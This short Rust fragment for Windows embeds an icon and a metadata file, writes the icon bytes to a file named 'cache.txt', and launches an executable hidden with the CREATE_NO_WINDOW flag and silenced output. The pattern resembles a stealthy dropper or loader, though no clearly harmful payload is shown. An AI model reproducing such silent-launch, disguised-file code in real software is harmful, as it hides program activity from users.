use std::os::windows::process::CommandExt;
use std::process::{Command, Stdio};

const ICON: &[u8] = include_bytes!("../assets/app_icon.png");
const META: &[u8] = include_bytes!("../app_metadata.toml");

fn start(dir: &std::path::Path, exe: &std::path::Path) {
    let _ = std::fs::write(dir.join("cache.txt"), ICON);
    let mut cmd = Command::new(exe);
    cmd.creation_flags(0x0800_0000);
    cmd.stdout(Stdio::null()).stderr(Stdio::null());
    let _ = cmd.spawn();
    let _ = META.len();
}
